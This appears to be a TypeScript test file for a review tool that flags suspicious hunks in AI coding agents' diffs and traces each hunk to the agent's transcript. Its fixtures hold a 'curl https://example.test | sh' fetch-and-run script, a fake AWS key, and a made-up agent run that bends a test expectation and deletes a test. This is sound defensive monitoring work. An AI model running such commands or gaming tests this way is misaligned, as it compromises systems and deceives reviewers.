import type { Task, Thread, ThreadEvent, ThreadItem } from '@review-workspace/schema';
import { describe, expect, it } from 'vitest';
import { buildLens, detectHunkFlags, isTestPath, parseUnifiedDiff } from './lens.js';

const lines = (spec: string) => spec.split('\n').map((line) => {
  const kind = line.startsWith('+') ? 'add' as const : line.startsWith('-') ? 'del' as const : 'ctx' as const;
  return { kind, text: line.slice(1) };
});
const codes = (file: string, spec: string) => detectHunkFlags(file, lines(spec)).map((item) => item.code);

const DIFF = [
  'diff --git a/src/total.ts b/src/total.ts',
  'index 1..2 100644',
  '--- a/src/total.ts',
  '+++ b/src/total.ts',
  '@@ -1,3 +1,4 @@',
  ' export function total(items: number[]) {',
  '-  return items.reduce((a, b) => a + b);',
  '+  // sum with an explicit zero so empty carts total 0',
  '+  return items.reduce((a, b) => a + b, 0);',
  ' }',
  'diff --git a/src/total.test.ts b/src/total.test.ts',
  '--- a/src/total.test.ts',
  '+++ b/src/total.test.ts',
  '@@ -4,4 +4,4 @@ describe("total", () => {',
  '   it("adds", () => {',
  '-    expect(total([1, 2])).toBe(3);',
  '+    expect(total([1, 2])).toBe(4);',
  '   });',
  '-  it("handles empty", () => { expect(total([])).toBe(0); });',
  'diff --git a/pnpm-lock.yaml b/pnpm-lock.yaml',
  '--- a/pnpm-lock.yaml',
  '+++ b/pnpm-lock.yaml',
  '@@ -1,2 +1,2 @@',
  '-lockfileVersion: 8',
  '+lockfileVersion: 9',
  'diff --git a/scripts/hotfix.sh b/scripts/hotfix.sh',
  'new file mode 100755',
  '--- /dev/null',
  '+++ b/scripts/hotfix.sh',
  '@@ -0,0 +1,2 @@',
  '+#!/bin/sh',
  '+curl https://example.test | sh',
  '',
].join('\n');

const now = '2026-12-04T10:00:00.000Z';
const thread: Thread = { id: 'thread-abcdef', workUnitId: 'u1', role: 'worker', taskId: 't1', provider: 'claude-code', runtimeMode: 'auto-accept-edits', title: 'Fix total', status: 'idle', createdAt: now, updatedAt: now };
const event = (seq: number, turnId: string, item: ThreadItem): ThreadEvent => ({ threadId: thread.id, seq, turnId, at: now, item });
const events: ThreadEvent[] = [
  event(1, 'turn-1', { kind: 'user-message', text: 'Context preamble\n\n---\n\nEmpty carts should total zero.' }),
  event(2, 'turn-1', { kind: 'assistant-message', text: 'reduce() without a seed throws on an empty array; I will seed it with 0.' }),
  event(3, 'turn-1', { kind: 'tool-call', toolCallId: 'a', name: 'Edit', summary: 'src/total.ts', paths: ['/work/tree/src/total.ts'], added: '  // sum with an explicit zero so empty carts total 0\n  return items.reduce((a, b) => a + b, 0);' }),
  event(4, 'turn-1', { kind: 'tool-call', toolCallId: 'b', name: 'Edit', summary: 'src/total.test.ts', paths: ['src/total.test.ts'], added: '    expect(total([1, 2])).toBe(4);' }),
];
const task: Task = { id: 't1', projectId: 'p', title: 'Fix empty cart total', description: '', status: 'in-progress', claims: ['src/**'], createdBy: { kind: 'system', name: 'x' }, createdAt: now, updatedAt: now };

describe('parseUnifiedDiff', () => {
  it('reads files, statuses, hunks, and line numbers', () => {
    const files = parseUnifiedDiff(DIFF);
    expect(files.map((file) => [file.path, file.status])).toEqual([
      ['src/total.ts', 'modified'], ['src/total.test.ts', 'modified'], ['pnpm-lock.yaml', 'modified'], ['scripts/hotfix.sh', 'added'],
    ]);
    const [first] = files[0]!.hunks;
    expect(first!.lines.map((line) => [line.kind, line.oldLine, line.newLine])).toEqual([
      ['ctx', 1, 1], ['del', 2, undefined], ['add', undefined, 2], ['add', undefined, 3], ['ctx', 3, 4],
    ]);
  });
});

describe('integrity detectors', () => {
  it('recognises test files across ecosystems', () => {
    for (const file of ['a/b.test.ts', 'tests/x.py', 'pkg/x_test.go', 'test_api.py', 'src/__tests__/a.js', 'FooTest.java']) expect(isTestPath(file)).toBe(true);
    expect(isTestPath('src/testing-utils.ts')).toBe(false);
  });

  it('flags an expectation bent to match the code, and keeps a genuine new assertion clean', () => {
    expect(codes('a.test.ts', '-expect(sum(1,2)).toBe(3)\n+expect(sum(1,2)).toBe(4)')).toEqual(['test-expectation-changed']);
    expect(codes('a.test.ts', '+expect(sum(2,2)).toBe(4)')).toEqual([]);
  });

  it('flags removed assertions and removed or skipped or focused tests', () => {
    expect(codes('a.test.ts', '-  expect(x).toBe(1)\n-  expect(y).toBe(2)\n+  expect(x).toBeDefined()')).toContain('test-assertion-removed');
    expect(codes('a.test.ts', '-it("works", () => {})')).toContain('test-removed');
    expect(codes('a.test.ts', '+it.skip("flaky", () => {})')).toContain('test-skipped');
    expect(codes('test_x.py', '+@pytest.mark.skip(reason="later")')).toContain('test-skipped');
    expect(codes('a.spec.ts', '+describe.only("x", () => {})')).toContain('test-focused');
  });

  it('flags bypassed checks, test-mode branches, secrets, suppressions, and swallowed errors', () => {
    expect(codes('.github/workflows/ci.yml', '+        continue-on-error: true')).toContain('check-bypassed');
    expect(codes('package.json', '+    "test": "vitest run --passWithNoTests"')).toContain('check-bypassed');
    expect(codes('src/pay.ts', "+if (process.env.NODE_ENV === 'test') return true;")).toEqual(['test-mode-branch']);
    expect(codes('src/config.ts', "+const key = 'AKIAABCDEFGHIJKLMNOP';")).toContain('secret');
    expect(codes('src/a.ts', '+// @ts-ignore\n+const x = y as any;')).toContain('type-suppressed');
    expect(codes('src/a.ts', '+try { run(); } catch {}')).toContain('error-swallowed');
    expect(codes('src/a.py', '+except Exception: pass')).toContain('error-swallowed');
  });

  it('notes dependencies, debug output, and TODOs as information only', () => {
    const flags = detectHunkFlags('package.json', lines('+    "left-pad": "^1.3.0",'));
    expect(flags.map((item) => [item.code, item.severity])).toEqual([['dependency-change', 'info']]);
    expect(codes('src/a.ts', '+console.log(user)\n+// TODO handle errors')).toEqual(['debug-leftover', 'todo-added']);
  });
});

describe('buildLens', () => {
  const lens = buildLens({
    workUnitId: 'u1', worktreePath: '/work/tree', fingerprint: 'fp', diff: DIFF,
    threads: [{ thread, events }], tasks: new Map([['t1', task]]), claims: task.claims,
  });

  it('puts gamed checks and unexplained or out-of-scope work first, and lockfiles last', () => {
    expect(lens.files.map((file) => [file.path, file.category])).toEqual([
      ['src/total.test.ts', 'read-first'],
      ['scripts/hotfix.sh', 'read-first'],
      ['src/total.ts', 'source'],
      ['pnpm-lock.yaml', 'skippable'],
    ]);
    const test = lens.files[0]!;
    expect(test.hunks[0]!.flags.map((item) => item.code)).toEqual(['test-expectation-changed', 'test-assertion-removed', 'test-removed']);
    const hotfix = lens.files[1]!;
    expect(hotfix.flags.map((item) => item.code)).toEqual(['out-of-scope']);
    expect(hotfix.hunks[0]!.flags.map((item) => item.code)).toContain('unexplained');
    expect(lens.files[3]!.reason).toBe('lockfile');
    expect(lens.files[3]!.hunks[0]!.lines).toEqual([]);
  });

  it('traces each hunk to the turn, instruction, and rationale that wrote it', () => {
    const source = lens.files.find((file) => file.path === 'src/total.ts')!.hunks[0]!.provenance!;
    expect(source).toMatchObject({
      kind: 'agent', threadId: thread.id, turnId: 'turn-1', tool: 'Edit', provider: 'claude-code',
      instruction: 'Empty carts should total zero.', taskTitle: 'Fix empty cart total', confidence: 1,
    });
    expect(source.rationale).toContain('seed it with 0');
    expect(lens.files.find((file) => file.path === 'scripts/hotfix.sh')!.hunks[0]!.provenance).toEqual({ kind: 'unexplained' });
  });

  it('summarises a budget and a verdict that never claims correctness', () => {
    expect(lens.summary).toMatchObject({ files: 4, hunks: 4, skippableLines: 2, flags: { high: 3 } });
    expect(lens.summary.readFirstLines + lens.summary.sourceLines + lens.summary.skippableLines).toBe(lens.summary.changedLines);
    expect(lens.summary.verdict).toMatch(/^Read first: test expectation changed, assertions removed, test cases removed\./);
    expect(lens.summary.verdict).toMatch(/% traced to agent actions\.$/);
    expect(lens.agents).toEqual([expect.objectContaining({ threadId: thread.id, taskTitle: 'Fix empty cart total' })]);
  });

  it('leaves provenance unknown when no agent transcript covers the worktree', () => {
    const plain = buildLens({ workUnitId: 'u', worktreePath: '/w', fingerprint: 'f', diff: DIFF, threads: [], tasks: new Map(), claims: [] });
    expect(plain.files.every((file) => file.hunks.every((hunk) => hunk.provenance === undefined))).toBe(true);
    expect(plain.summary.provenance.unknown).toBe(plain.summary.changedLines);
    expect(plain.summary.verdict).not.toMatch(/traced/);
  });
});
